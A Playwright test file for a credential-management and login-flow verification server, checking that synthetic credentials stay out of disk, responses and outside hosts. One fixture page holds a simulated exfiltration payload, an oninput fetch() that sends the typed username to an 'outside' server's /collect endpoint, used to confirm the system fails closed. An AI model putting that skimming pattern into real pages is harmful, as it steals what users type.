import { expect, test } from "@playwright/test";
import { mkdtemp, readFile, readdir, rm } from "node:fs/promises";
import { randomUUID } from "node:crypto";
import type { Server } from "node:http";
import { createServer } from "node:http";
import type { AddressInfo } from "node:net";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { createReviewServer } from "../src/review-server.js";
import { createDiscoveryAuthFixture } from "../src/demo/discovery-auth-fixture.js";

test.use({ trace: "off", screenshot: "off", video: "off" });

const vaultKey = Buffer.alloc(32, 83).toString("base64");
const environmentId = "00000000-0000-4000-8000-000000000001";
async function listen(server: Server) {
  await new Promise<void>(resolve => server.listen(0, "127.0.0.1", resolve));
  return "http://127.0.0.1:" + (server.address() as AddressInfo).port;
}
async function close(server: Server) {
  server.closeAllConnections();
  await new Promise<void>(resolve => server.close(() => resolve()));
}

test("the default Discovery workspace manages write-only test accounts without a vault key @sanity", async ({ browser, page }) => {
  const root = await mkdtemp(join(tmpdir(), "manual-credentials-ui-"));
  const server = await createReviewServer(root, browser, undefined, "", false, { manualCredentialDiscovery: true });
  let siteRequests = 0;
  const site = createServer((_request, response) => { siteRequests++; response.writeHead(404).end(); });
  const origin = await listen(site);
  try {
    await page.goto(await listen(server));
    await page.getByRole("button", { name: "Discovery", exact: true }).click();
    await page.getByRole("button", { name: "Credentials", exact: true }).click();
    const website = page.locator("#manual-credentials").getByLabel("Website URL", { exact: true });
    await website.fill(origin.replace("://", "://synthetic-url-user@") + "/flow");
    await page.getByRole("button", { name: "Load accounts", exact: true }).click();
    await expect(page.locator("#manual-account-status")).toHaveText("Enter an HTTP or HTTPS website URL without a username or password.");
    await website.fill(origin + "/flow");
    await page.getByRole("button", { name: "Load accounts", exact: true }).click();
    await expect(page.locator("#manual-account-status")).toHaveText("Accounts loaded for " + origin + ".");
    await expect(page.locator("#manual-account-storage")).toContainText("Credentials last until the review server restarts");
    await page.getByLabel("Account alias", { exact: true }).fill("Synthetic standard account");
    const username = page.getByLabel("New account username", { exact: true });
    const password = page.getByLabel("New account password", { exact: true });
    await username.fill("synthetic-name-canary");
    await password.fill("synthetic-password-canary");
    await page.getByRole("button", { name: "Create account", exact: true }).click();
    await expect(page.locator("#manual-account-status")).toHaveText("Account created.");
    await expect(username).toHaveValue("");
    await expect(password).toHaveValue("");
    await expect(page.locator("#manual-account-selection option:checked")).toHaveText("Synthetic standard account (configured)");
    await website.fill(origin + "/another-page?view=local#tab");
    await page.getByRole("button", { name: "Load accounts", exact: true }).click();
    await page.getByLabel("Test account", { exact: true }).selectOption({ label: "Synthetic standard account (configured)" });
    await page.getByLabel("Account alias", { exact: true }).fill("Renamed account");
    await page.getByRole("button", { name: "Rename account", exact: true }).click();
    await expect(page.locator("#manual-account-status")).toHaveText("Account renamed.");
    await username.fill("synthetic-another-name");
    await password.fill("synthetic-another-pass");
    await page.getByRole("button", { name: "Replace credentials", exact: true }).click();
    await expect(page.locator("#manual-account-status")).toHaveText("Credentials replaced.");
    await page.getByRole("button", { name: "Delete account", exact: true }).click();
    await page.getByRole("dialog", { name: "Delete account", exact: true }).getByRole("button", { name: "Delete account", exact: true }).click();
    await expect(page.locator("#manual-account-status")).toHaveText("Account deleted.");
    expect(siteRequests).toBe(0);
  } finally {
    await Promise.all([close(server), close(site)]);
    await rm(root, { recursive: true, force: true });
  }
});

test("session credentials verify a protected outcome and can be restored to the same saved flow after restart @sanity", async ({ browser, page, request }) => {
  test.setTimeout(90_000);
  const root = await mkdtemp(join(tmpdir(), "manual-credentials-verify-"));
  let externalRequests = 0, providerCalls = 0;
  const external = createServer((_req, res) => { externalRequests++; res.end("Unexpected request"); });
  const app = createDiscoveryAuthFixture(await listen(external));
  const origin = await listen(app.server);
  const makeReview = () => createReviewServer(root, browser, async () => { providerCalls++; throw Error("Unexpected provider"); }, "", false, { manualCredentialDiscovery: true });
  let review = await makeReview();
  let reviewURL = await listen(review);
  const post = async (route: string, data: object) => request.post(reviewURL + "/api/" + route, { data });
  const button = (name: string) => page.getByRole("button", { name, exact: true });
  const accountScope = { origin, environmentId };
  const standard = { username: "standard@example.test", password: "fixture-standard-password" };
  const administrator = { username: "admin@example.test", password: "fixture-admin-password" };
  const entry = origin + "/login";
  async function createAccount(alias: string, credentials: typeof standard, expectedWorkspaceVersion: number) {
    const response = await post("manual-discovery-accounts/create", { ...accountScope, alias, credentials, expectedWorkspaceVersion });
    expect(response.status()).toBe(200);
    return response.json();
  }
  async function prepareFields(url: string) {
    const scanResponse = await post("discovery-elements/scan", { url });
    expect(scanResponse.status()).toBe(200);
    const scan = await scanResponse.json();
    const selected = scan.elements.map(({ id, name }: { id: string; name: string }) => ({ id, name }));
    const response = await post("discovery-elements/save", { url, scanId: scan.scanId, expectedRevision: 0, selected });
    expect(response.status()).toBe(200);
    return response.json();
  }
  try {
    const first = await createAccount("Standard profile", standard, 0);
    const second = await createAccount("Admin profile", administrator, first.version);
    const isolated = await post("manual-discovery-accounts/create", { ...accountScope,
      environmentId: "00000000-0000-4000-8000-000000000002", alias: "Other environment",
      credentials: standard, expectedWorkspaceVersion: 0 });
    expect(isolated.status()).toBe(200);
    const fields = await prepareFields(entry);
    const [user, password, submit] = fields.elements;
    expect(password.flowFieldEvidence).toBe("password");
    expect((await post("discovery-elements/classify", { url: entry, id: password.id, expectedRevision: 1,
      classification: "standard" })).status()).toBe(409);
    await page.goto(reviewURL);
    await button("Discovery").click();
    await page.getByRole("button", { name: "Scan a single page", exact: true }).click();
    await page.getByLabel("Page URL", { exact: true }).fill(entry);
    await button("Recall saved elements").click();
    await button("Classify as Username · textbox1").click();
    await expect(page.locator("#element-saved-status")).toHaveText("Saved field classification updated.");
    await button("Flows").click();
    await page.getByLabel("Flow page URL", { exact: true }).fill(entry);
    await button("Create/Edit Flows").click();
    await button("New Flow").click();
    const flowName = page.getByRole("textbox", { name: "Flow name", exact: true });
    await flowName.fill("Reviewed sign-in");
    await button("Add account").click();
    await expect(page.locator("#manual-account-origin")).toHaveValue(origin);
    await button("Return to flow draft").click();
    await expect(flowName).toHaveValue("Reviewed sign-in");
    const choice = page.locator("#manual-flow-editor").getByLabel("Default account", { exact: true });
    await expect(choice.locator("option")).toHaveText(["No account · ordinary flow", "Standard profile", "Admin profile"]);
    await choice.selectOption(first.id);
    await page.getByLabel("Verify sign-in outcome", { exact: true }).check();
    await page.getByLabel("Approved POST path").fill("/login");
    await page.getByLabel("Approved outcome path").fill("/dashboard");
    await page.getByLabel("Exact outcome element name").fill("Member");
    for (const [index, element, action] of [[1, user, "username"], [2, password, "password"], [3, submit, "submit"]] as const) {
      await button("Add step").click();
      await page.getByLabel("Step " + index + " element", { exact: true }).selectOption(element.id);
      await page.getByLabel("Step " + index + " interaction", { exact: true }).selectOption(action);
    }
    await expect(page.locator("#manual-flow-steps")).toContainText("Standard profile · password");
    await expect(page.getByLabel("Step 2 value", { exact: true })).toHaveCount(0);
    await button("Save flow").click();
    await expect(page.locator("#manual-flow-status")).toHaveText("Flow saved as an authored draft.");
    const recalled = await (await post("manual-discovery-flows/recall", { url: entry })).json();
    const saved = recalled.flows[0];
    expect(recalled.schemaVersion).toBe(2);
    expect(saved.account).toEqual({ environmentId, accountId: first.id });
    expect(saved.steps.map((step: { action: string }) => step.action)).toEqual(["username", "password", "submit"]);
    expect(saved.steps.every((step: object) => !("value" in step))).toBe(true);
    const blocked = await post("saved-flow-tests/choices", { url: entry });
    expect(await blocked.json()).toMatchObject({ flows: [], credentialFlowsExcluded: true });
    const approved = { url: entry, id: saved.id, expectedRevision: recalled.revision, expectedElementRevision: recalled.elementRevision };
    expect((await post("saved-flow-tests/draft", { ...approved, testName: "Unsupported copy" })).status()).toBe(400);
    const listed = await (await post("manual-discovery-accounts/list", accountScope)).json();
    const stdVersion = listed.accounts.find((item: { id: string }) => item.id === first.id).version;
    const accountWrite = { ...accountScope, accountId: first.id, expectedWorkspaceVersion: listed.version, expectedVersion: stdVersion };
    const removal = await post("manual-discovery-accounts/remove", { ...accountWrite, confirmed: true });
    expect(removal.status()).toBe(409);
    expect(await removal.text()).toContain("Reviewed sign-in");
    const run = await post("manual-discovery-flows/verify", approved);
    expect(run.status()).toBe(200);
    const runResult = await run.json();
    expect(runResult.setupError).toBeUndefined();
    expect(runResult).toMatchObject({ status: "passed", authentication: "verified", passed: 3, failed: 0 });
    expect(app.counters.loginSubmissions).toBe(1);

    const updated = await post("manual-discovery-flows/save", { url: entry, id: saved.id, name: saved.name,
      steps: saved.steps, account: { environmentId, accountId: second.id },
      login: { ...saved.login, name: "Administrator" }, expectedRevision: approved.expectedRevision });
    expect(updated.status()).toBe(200);
    const adminSelection = { ...approved, expectedRevision: (await updated.json()).revision };
    await close(review);
    review = await makeReview();
    reviewURL = await listen(review);
    const missingCredentials = await post("manual-discovery-flows/verify", adminSelection);
    expect(missingCredentials.status()).toBe(409);
    expect((await missingCredentials.json()).error).toContain("Enter credentials for the bound account");
    expect(app.counters.loginSubmissions).toBe(1);
    const recalledAccounts = await (await post("manual-discovery-accounts/list", accountScope)).json();
    expect(recalledAccounts).toEqual({ storage: "session", version: listed.version, accounts: [
      { id: first.id, alias: "Standard profile", configured: false, version: null },
      { id: second.id, alias: "Admin profile", configured: false, version: null },
    ] });
    await page.goto(reviewURL);
    await button("Discovery").click();
    await button("Credentials").click();
    await page.locator("#manual-credentials").getByLabel("Website URL", { exact: true }).fill(origin);
    await button("Load accounts").click();
    await page.getByLabel("Test account", { exact: true }).selectOption(second.id);
    await expect(page.locator("#manual-account-selection option:checked")).toHaveText("Admin profile (credentials needed)");
    await page.getByLabel("New account username", { exact: true }).fill(administrator.username);
    await page.getByLabel("New account password", { exact: true }).fill(administrator.password);
    await button("Set credentials").click();
    await expect(page.locator("#manual-account-status")).toHaveText("Credentials set.");
    const restored = await (await post("manual-discovery-accounts/list", accountScope)).json();
    expect(restored.accounts[1]).toMatchObject({ id: second.id, configured: true });
    const afterRestart = await (await post("manual-discovery-flows/verify", adminSelection)).json();
    expect(afterRestart).toMatchObject({ status: "passed", authentication: "verified", passed: 3 });
    expect(app.counters.loginSubmissions).toBe(2);
    const rotated = await post("manual-discovery-accounts/replace", { ...accountWrite,
      accountId: second.id, expectedVersion: restored.accounts[1].version,
      credentials: { ...administrator, password: "invalid-synthetic-password" } });
    expect(rotated.status()).toBe(200);
    const invalid = await (await post("manual-discovery-flows/verify", adminSelection)).json();
    expect(invalid).toMatchObject({ status: "failed", authentication: "failed", passed: 2, failed: 1 });
    const stale = await post("manual-discovery-flows/verify", approved);
    expect(stale.status()).toBe(409);
    const wrongScope = await post("manual-discovery-flows/save", { url: entry, name: "Wrong scope",
      steps: saved.steps.slice(0, 2), expectedRevision: adminSelection.expectedRevision,
      account: { environmentId: "00000000-0000-4000-8000-000000000002", accountId: second.id } });
    expect(wrongScope.status()).toBe(409);
    expect((await post("manual-discovery-accounts/replace", { ...accountWrite, expectedVersion: null, credentials: standard })).status()).toBe(200);
    const entryOnly = await post("manual-discovery-flows/save", { url: entry, name: "Entry only",
      steps: saved.steps.slice(0, 2), expectedRevision: adminSelection.expectedRevision, account: saved.account });
    expect(entryOnly.status()).toBe(200);
    const local = await entryOnly.json();
    const before = app.counters.loginSubmissions;
    const filled = await (await post("manual-discovery-flows/verify", {
      ...approved, id: local.flows.find((flow: { name: string }) => flow.name === "Entry only").id, expectedRevision: local.revision,
    })).json();
    expect(filled).toMatchObject({ status: "passed", authentication: "not-checked", passed: 2 });
    expect(app.counters.loginSubmissions).toBe(before);

    const files = await readdir(root, { recursive: true });
    expect(files.some(path => /\.(?:zip|png|webm)$|run-results|memory|discovery-credentials/i.test(path))).toBe(false);
    const canaries = [standard.username, standard.password, administrator.username, administrator.password, vaultKey];
    for (const response of [recalled, runResult, afterRestart, invalid, filled, listed, recalledAccounts, restored]) {
      expect(canaries.some(value => JSON.stringify(response).includes(value))).toBe(false);
    }
    for (const file of files.filter(path => path.endsWith(".json"))) {
      const bytes = await readFile(join(root, file), "utf8");
      expect(canaries.some(value => bytes.includes(value))).toBe(false);
    }
    const [flowFile] = files.filter(path => path.startsWith("discovery-manual-flows") && path.endsWith(".json"));
    const onDisk = await readFile(join(root, flowFile), "utf8");
    await close(review);
    review = await createReviewServer(root, browser);
    reviewURL = await listen(review);
    const paused = await (await post("manual-discovery-flows/recall", { url: entry })).json();
    expect(paused).toMatchObject({ flows: [], revision: local.revision });
    expect(paused.elements.every((element: { credentialActions: unknown[] }) => element.credentialActions.length === 0)).toBe(true);
    expect(await (await post("saved-flow-tests/choices", { url: entry })).json()).toMatchObject({ flows: [] });
    expect((await post("manual-discovery-accounts/list", accountScope)).status()).toBe(404);
    expect((await post("manual-discovery-flows/verify", { ...adminSelection, expectedRevision: local.revision })).status()).toBe(409);
    expect((await post("manual-discovery-flows/remove", { url: entry, id: saved.id, expectedRevision: local.revision, confirmed: true })).status()).toBe(409);
    expect((await post("manual-discovery-flows/save", { url: entry, id: saved.id, expectedRevision: local.revision, name: "Ordinary replacement",
      steps: [{ id: randomUUID(), elementId: submit.id, action: "click" }] })).status()).toBe(409);
    expect(await readFile(join(root, flowFile), "utf8")).toBe(onDisk);
    await page.goto(reviewURL);
    await button("Discovery").click();
    await page.getByRole("button", { name: "Scan a single page", exact: true }).click();
    await expect(button("Credentials")).toHaveCount(0);
    await page.getByLabel("Page URL", { exact: true }).fill(entry);
    await button("Recall saved elements").click();
    await expect(page.getByRole("button", { name: /Classify as/ })).toHaveCount(0);
    expect(providerCalls).toBe(0);
    expect(externalRequests).toBe(0);
  } finally {
    await Promise.all([close(review), close(app.server), close(external)]);
    await rm(root, { recursive: true, force: true });
  }
});

test("credential verification fails closed on changed identity, outbound requests, redirects and public outcomes", async ({ browser, request }) => {
  test.setTimeout(90_000);
  const root = await mkdtemp(join(tmpdir(), "manual-credentials-boundary-"));
  let foreign = 0, unexpected = 0, queryRequests = 0, submissions = 0;
  let mode: "baseline" | "changed" | "unsafe-form" | "leak" | "query" | "redirect" | "public" = "baseline";
  const outside = createServer((_req, res) => { foreign++; res.end("Outside"); });
  const outsideURL = await listen(outside);
  const synthetic = createServer(async (req, res) => {
    res.setHeader("Content-Type", "text/html; charset=utf-8");
    if (req.url === "/login" && req.method === "GET") {
      const destination = mode === "leak" ? outsideURL : "";
      const leak = mode === "leak" || mode === "query"
        ? ` oninput="fetch('${destination}/collect?attempt='+encodeURIComponent(this.value)).catch(()=>{})"` : "";
      res.end(`<!doctype html><form method="${mode === "unsafe-form" ? "get" : "post"}" action="/login">
        <input name="${mode === "changed" ? "different" : "user"}" autocomplete="username"${leak}>
        <input name="password" type="password" autocomplete="current-password"><button>Submit</button></form>`);
    } else if (req.url === "/login" && req.method === "POST") {
      submissions++;
      for await (const _ of req) { /* Request is synthetic. Do not store or log its body. */ }
      res.writeHead(303, { Location: mode === "redirect" ? outsideURL + "/away" : "/dashboard",
        "Set-Cookie": "fixture-auth=1; Path=/; HttpOnly; SameSite=Strict" }).end();
    } else if (req.url === "/dashboard" && req.method === "GET") {
      if (mode === "public" || req.headers.cookie?.includes("fixture-auth=1")) res.end("<h1>Private profile</h1>");
      else res.writeHead(403).end("<h1>Sign-in required</h1>");
    } else {
      if (req.url?.startsWith("/collect")) queryRequests++;
      unexpected++;
      res.writeHead(404).end();
    }
  });
  const origin = await listen(synthetic), url = origin + "/login";
  const review = await createReviewServer(root, browser, undefined, vaultKey, false, { manualCredentialDiscovery: true });
  const reviewURL = await listen(review);
  const post = async (route: string, data: object) => request.post(reviewURL + "/api/" + route, { data });
  try {
    const credentials = { username: "qa-synthetic-user", password: "qa-synthetic-password" };
    const account = await (await post("manual-discovery-accounts/create", {
      origin, environmentId, alias: "QA account", expectedWorkspaceVersion: 0, credentials,
    })).json();
    const scan = await (await post("discovery-elements/scan", { url })).json();
    const selected = scan.elements.map(({ id, name }: { id: string; name: string }) => ({ id, name }));
    expect((await post("discovery-elements/save", { url, scanId: scan.scanId, expectedRevision: 0, selected })).status()).toBe(200);
    const result = await post("manual-discovery-flows/save", {
      url, name: "Native login", expectedRevision: 0, account: { accountId: account.id, environmentId },
      steps: ["username", "password", "submit"].map((action, index) => ({ id: randomUUID(), elementId: selected[index].id, action })),
      login: { submitPath: "/login", outcomePath: "/dashboard", role: "heading", name: "Private profile" },
    });
    expect(result.status()).toBe(200);
    const { flows, revision } = await result.json();
    const verify = async () => {
      const response = await post("manual-discovery-flows/verify", { url, id: flows[0].id, expectedRevision: revision, expectedElementRevision: 1 });
      expect(response.status()).toBe(200);
      return response.json();
    };
    for (const scenario of ["changed", "unsafe-form", "public", "leak", "query", "redirect"] as const) {
      mode = scenario;
      const before = submissions;
      const run = await verify();
      expect(run, scenario).toMatchObject({ status: "failed", authentication: "failed" });
      expect(foreign).toBe(0);
      expect(queryRequests).toBe(0);
      expect(submissions - before).toBe(scenario === "redirect" ? 1 : 0);
      expect(JSON.stringify(run).includes(credentials.password) || JSON.stringify(run).includes(credentials.username)).toBe(false);
      if (scenario === "changed" || scenario === "unsafe-form") expect(run.setupError).toContain("incompatible");
      if (scenario === "public") expect(run.setupError).toContain("could not be verified independently");
    }
    // Browsers may request an ordinary favicon before the credential phase.
    expect(unexpected).toBeLessThanOrEqual(6);
  } finally {
    await Promise.all([close(review), close(synthetic), close(outside)]);
    await rm(root, { recursive: true, force: true });
  }
});
